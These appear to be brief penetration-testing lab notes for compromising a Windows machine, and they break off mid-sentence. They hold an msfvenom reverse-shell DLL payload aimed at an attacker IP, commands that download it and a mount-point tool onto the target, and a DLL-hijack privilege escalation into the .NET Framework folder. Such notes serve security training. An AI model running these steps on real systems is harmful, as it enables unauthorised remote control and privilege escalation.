searchsploit the f out of everything, 

combine both exploits and get creds and rdp. 
privesc via total AV method 
```
─$ msfvenom -p windows/meterpreter/reverse_tcp lhost=192.168.118.14 lport=443 -f dll > version.dll

```
wget https://github.com/googleprojectzero/symboliclink-testing-tools/releases/download/v1.0/Release.7z
```

```
7za e Release.7z 
```
```
PS C:\Users\arthur> wget http://192.168.118.14/version.dll -UseBasicParsing -OutFile version.dll
PS C:\Users\arthur> wget http://192.168.118.14/CreateMountPoint.exe -UseBasicParsing -OutFile CreateMountPoint.exe
````
```
PS C:\Users\arthur> mkdir mount
PS C:\Users\arthur> mv .\version.dll .\mount\
```

```
.\CreateMountPoint.exe "C:\Users\arthur\mount\" "C:\Windows\Microsoft.NET\Framework\v4.0.30319"
```



or upload malicios jar payload to glassfish or replace 